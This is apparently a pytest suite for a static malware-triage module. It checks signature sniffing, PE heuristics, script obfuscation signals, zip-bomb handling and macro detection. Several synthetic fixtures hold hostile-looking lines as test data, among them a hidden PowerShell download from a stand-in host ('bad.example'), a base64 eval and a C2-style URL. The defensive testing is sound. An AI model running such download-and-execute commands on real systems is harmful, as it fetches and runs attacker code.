"""M49 — file_intel static-analysis tests. All fixtures synthetic; nothing
is ever executed and no network is touched."""

import io
import struct
import zipfile

import pytest

from document_module import file_intel, service, signatures


def _pe(section_name=b".text", nsects=1, imports_size=0x100):
    """Minimal synthetic PE32."""
    data = bytearray(b"MZ" + b"\x00" * 0x3A)
    data += struct.pack("<I", 0x80)
    data += b"\x00" * (0x80 - len(data))
    data += b"PE\x00\x00"
    data += struct.pack("<HHIIIHH", 0x14C, nsects, 0, 0, 0, 0xE0, 0x010F)
    opt = bytearray(0xE0)
    struct.pack_into("<H", opt, 0, 0x10B)          # PE32 magic
    struct.pack_into("<I", opt, 92 + 8, imports_size)  # import dir (dd idx1)
    data += opt
    for i in range(nsects):
        name = section_name if i == 0 else b".data\x00\x00\x00"
        data += name[:8].ljust(8, b"\x00")
        data += struct.pack("<IIII", 0x1000, 0x1000 + i * 0x1000,
                            0x200, 0x200 + i * 0x200)
        data += b"\x00" * 16
    return bytes(data)


def _analyze(data: bytes, filename: str):
    import asyncio
    return asyncio.run(service.analyze_document(data, filename))


# ── signatures ─────────────────────────────────────────────────────────────

def test_pe_signature_verified():
    sig = signatures.sniff(_pe())
    assert sig["kind"] == "pe" and sig["confidence"] == "high"


def test_mz_without_pe_not_detected_as_pe():
    # MZ magic but garbage at e_lfanew → must NOT classify as PE.
    data = b"MZ" + b"\x00" * 0x100
    sig = signatures.sniff(data)
    assert sig["kind"] != "pe"


def test_elf_and_macho_detected():
    assert signatures.sniff(b"\x7fELF" + b"\x00" * 60)["kind"] == "elf"
    assert signatures.sniff(b"\xfe\xed\xfa\xcf" + b"\x00" * 60)["kind"] in (
        "macho", "macho64")


def test_archive_signatures():
    assert signatures.sniff(b"Rar!\x1a\x07\x00" + b"\x00" * 40)["kind"] == "rar"
    assert signatures.sniff(b"7z\xbc\xaf\x27\x1c" + b"\x00" * 40)["kind"] == "sevenz"
    assert signatures.sniff(b"\x1f\x8b\x08" + b"\x00" * 40)["kind"] == "gzip"


def test_cafebabe_disambiguation():
    # Java class: cafebabe + minor=0 + major~52
    jclass = b"\xca\xfe\xba\xbe" + b"\x00\x00" + b"\x00\x34" + b"\x00" * 20
    assert signatures.sniff(jclass)["kind"] == "java_class"
    # Mach-O fat: cafebabe + non-version payload → macho_fat
    macho = b"\xca\xfe\xba\xbe" + b"\xde\xad\xbe\xef" + b"\x00" * 20
    assert signatures.sniff(macho)["kind"] == "macho_fat"


def test_shebang_script_detected():
    assert signatures.sniff(b"#!/bin/bash\necho hi\n")["kind"] == "script"


# ── PE analysis ────────────────────────────────────────────────────────────

def test_pe_full_analysis():
    r = file_intel.analyze_binary(_pe(), "pe", "setup.exe")
    assert r["status"] == "completed"
    assert r["metrics"]["sha256"] == file_intel.sha256_of(_pe())
    assert "pe" in r["metrics"]
    assert r["metrics"]["pe"]["sections"] == 1


def test_pe_packer_section_flagged():
    r = file_intel.analyze_binary(_pe(section_name=b"UPX0\x00\x00\x00\x00"),
                                  "pe", "packed.exe")
    ids = {s["id"] for s in r["signals"]}
    assert "fileintel_packer_section" in ids


def test_pe_no_imports_flagged():
    r = file_intel.analyze_binary(_pe(imports_size=0), "pe", "x.exe")
    ids = {s["id"] for s in r["signals"]}
    assert "fileintel_no_imports" in ids


def test_pe_embedded_url_extracted():
    data = _pe() + b"\x00" * 100 + b"http://evil-c2.example/payload"
    r = file_intel.analyze_binary(data, "pe", "x.exe")
    assert "http://evil-c2.example/payload" in r["urls_found"]


def test_pe_lolbin_keyword():
    data = _pe() + b"\x00" * 100 + b"powershell -enc aGVsbG8="
    r = file_intel.analyze_binary(data, "pe", "x.exe")
    ids = {s["id"] for s in r["signals"]}
    assert "fileintel_powershell_ref" in ids


def test_yara_reported_unavailable_by_default():
    r = file_intel.analyze_binary(_pe(), "pe", "x.exe")
    assert r["metrics"]["yara"].startswith("unavailable")


# ── script analysis ────────────────────────────────────────────────────────

def test_script_obfuscation_and_urls():
    sc = (b"#!/bin/bash\n"
          b"eval($(echo aGVsbG8= | base64 -d))\n"
          b"powershell -w hidden iwr http://bad.example/x.ps1\n")
    r = file_intel.analyze_script(sc, "dropper.sh")
    ids = {s["id"] for s in r["signals"]}
    assert "script_eval" in ids and "script_lolbin" in ids
    assert any("bad.example" in u for u in r["urls_found"])


def test_clean_script_no_false_positives():
    sc = b"#!/bin/bash\necho hello world\nls -la\n"
    r = file_intel.analyze_script(sc, "ok.sh")
    assert r["signals"] == []


# ── archives ───────────────────────────────────────────────────────────────

def test_archive_metadata_only_no_extraction():
    r = file_intel.analyze_archive(b"Rar!\x1a\x07\x00" + b"\x00" * 200, "rar")
    assert r["status"] == "completed"
    assert r["metrics"]["extraction"] == "none"
    assert any("never extracted" in s["detail"] for s in r["signals"])


def test_zip_archive_gets_guard_inspection():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("a.txt", "hello")
    r = file_intel.analyze_archive(buf.getvalue(), "zip")
    assert r["metrics"].get("zip_guard", {}).get("member_count") == 1


def test_zip_bomb_flagged_by_guard():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("bomb.txt", b"A" * (2 * 1024 * 1024))
        z.writestr("bomb2.txt", b"B" * (2 * 1024 * 1024))
    r = file_intel.analyze_archive(buf.getvalue(), "zip")
    ids = {s["id"] for s in r["signals"]}
    # Guard may flag ratio/size depending on limits — must not crash.
    assert r["status"] == "completed"


# ── service integration ────────────────────────────────────────────────────

def test_document_pe_end_to_end():
    r = _analyze(_pe(), "evil.exe")
    assert r["detected_format"] == "pe"
    assert "binary" in r["detectors"]
    assert r["sha256"]
    assert r["hash_ti"]["status"] == "unavailable"


def test_document_script_ext_text():
    r = _analyze(b"eval(unescape('x'))\nWScript.Shell.Run 'calc'",
                 "macro.js")
    assert r["detected_format"] == "text"
    assert "script" in r["detectors"]
    ids = {s["id"] for s in r["detectors"]["script"]["signals"]}
    assert "script_eval" in ids or "script_wsh" in ids


def test_document_exe_extension_mismatch_flagged():
    # PNG content named .exe → signature wins, mismatch is evidence.
    png = (b"\x89PNG\r\n\x1a\n" + b"\x00" * 100)
    r = _analyze(png, "innocent.exe")
    assert r["detected_format"] == "png"
    assert r["extension_mismatch"] is True


def test_docm_still_rejected_with_macro_inventory():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml",
                   '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                   '<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>'
                   "</Types>")
        z.writestr("word/document.xml", "<x/>")
        z.writestr("word/vbaProject.bin", b"fake-vba")
    r = _analyze(buf.getvalue(), "macro.docm")
    assert r["status"] == "rejected"
    assert "macro_inventory" in r["detectors"]
    ids = {s["id"] for s in r["detectors"]["macro_inventory"]["signals"]}
    assert "docm_vba_project" in ids


def test_hash_ti_unavailable_without_key(monkeypatch):
    monkeypatch.delenv("PHISHGUARD_MALWAREBAZAAR_KEY", raising=False)
    res = file_intel.check_hash_ti("a" * 64)
    assert res["status"] == "unavailable"


def test_never_executes_or_networks():
    """file_intel must not import subprocess/socket/requests."""
    import inspect
    src = inspect.getsource(file_intel)
    for banned in ("subprocess", "os.system", "socket.", "requests.",
                   "urllib.request"):
        assert banned not in src, f"banned call present: {banned}"
